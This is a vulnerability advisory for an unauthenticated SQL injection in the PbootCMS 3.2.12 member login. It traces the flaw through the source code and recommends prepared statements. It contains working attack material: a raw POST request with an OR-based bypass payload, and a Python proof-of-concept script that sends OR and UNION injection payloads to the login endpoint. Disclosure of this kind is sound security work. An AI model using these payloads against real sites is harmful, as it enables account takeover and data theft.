<img width="1918" height="1075" alt="image" src="https://github.com/user-attachments/assets/9e0fb633-f1c9-476a-939e-9e90c1774088" />

# VULN-01: PbootCMS 3.2.12 Member Login SQL Injection

## Title

PbootCMS 3.2.12 Member Login SQL Injection Allows Unauthenticated Authentication Bypass

## Product

PbootCMS

## Affected Version

3.2.12

## Vulnerability Type

- CWE-89: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')

## Severity

- Critical
- CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L
- Base Score: 9.8

## Overview

The frontend member login flow inserts the `username` parameter into SQL conditions without parameterized queries or safe escaping. A remote unauthenticated attacker can exploit this flaw to bypass authentication and log in as an arbitrary frontend member account.

## Audit Methodology

The issue was identified through static code review and validated through controlled dynamic testing in a local Docker environment using PHP 7.4, Apache, and SQLite.

## Audit Workflow

1. Reviewed `apps/home/controller/MemberController.php`.
2. Identified `post('username')` as attacker-controlled input.
3. Traced the value into `checkUsername()` and `login()`.
4. Followed the call chain into `apps/home/model/MemberModel.php` and `core/basic/Model.php`.
5. Confirmed direct concatenation of string-based `where()` conditions into SQL.
6. Reviewed the input filtering path and confirmed the absence of parameter binding and SQL escaping.
7. Executed SQL injection payloads against the login endpoint to validate exploitability.

## Affected Code Locations

File: `apps/home/controller/MemberController.php`

```php
$username = post('username');

if (! $this->model->checkUsername("username='$username' or useremail='$username' or usermobile='$username'")) {
    alert_back('用户账号不存在！');
}

if (! ! $login = $this->model->login("(username='$username' or useremail='$username' or usermobile='$username') AND password='$password'")) {
```

File: `apps/home/model/MemberModel.php`

```php
public function checkUsername($where)
{
    return parent::table('ay_member')->where($where)->find();
}
```

File: `core/basic/Model.php`

```php
} else {
    $this->sql['where'] .= $where . ')';
}
```

## Root Cause

User-controlled input is concatenated directly into SQL conditions. The application relies on raw string query construction instead of prepared statements, and the existing input filter does not provide SQL-safe escaping.

## Reproduction Steps

1. Deploy PbootCMS 3.2.12.
2. Ensure at least one frontend member account exists.
3. Send the following request:

```http
POST /member/login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin' OR '1'='1' -- &password=anything&checkcode=xxxx
```

4. Observe that the response returns a successful login result or the member center page.

## Embedded PoC Script

Source: `security_poc/register_and_sqli.py`

```python
# -*- coding: utf-8 -*-
"""Register a member, then test SQL injection login bypass"""
import requests

BASE = "http://localhost:8888"
S = requests.Session()
S.proxies = {"http": None, "https": None}
S.trust_env = False
S.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"

def sep(title):
    print("\n" + "=" * 64)
    print(f"  {title}")
    print("=" * 64)

sep("Step 1: Register a test member")
reg_url = f"{BASE}/index.php?member/register"
reg_data = {
    "username": "testuser001",
    "password": "Test123456",
    "rpassword": "Test123456",
    "checkcode": "",
}
r = S.post(reg_url, data=reg_data, timeout=10)
print(f"Register: HTTP {r.status_code}")
print(f"Response: {r.text[:200]}")

sep("Step 2: Verify normal login works")
login_url = f"{BASE}/index.php?member/login"
r2 = S.post(login_url, data={"username": "testuser001", "password": "Test123456", "checkcode": ""}, timeout=10)
print(f"Normal login: HTTP {r2.status_code}")
print(f"Response: {r2.text[:200]}")

sep("Step 3: SQL Injection Test")
payloads = [
    ("OR bypass with comment", "' OR '1'='1' -- ", "anything"),
    ("OR bypass inline", "' OR '1'='1", "anything"),
    ("UNION bypass", "' UNION SELECT 1,1,1,'a',1,1,1,1,1,1 -- ", "anything"),
]

for name, user, pwd in payloads:
    print(f"\n[*] Payload: {name}")
    r = S.post(login_url, data={"username": user, "password": pwd, "checkcode": ""}, timeout=10)
    print(f"HTTP {r.status_code}")
    print(r.text[:200])
```

## Impact

- Unauthenticated login as arbitrary frontend users
- Access to protected member data and functionality
- Potential account takeover and downstream abuse

## Remediation

- Replace string-based SQL construction with prepared statements
- Enforce parameter binding for all login-related database operations
- Review all raw string-based `where()` usage across the codebase
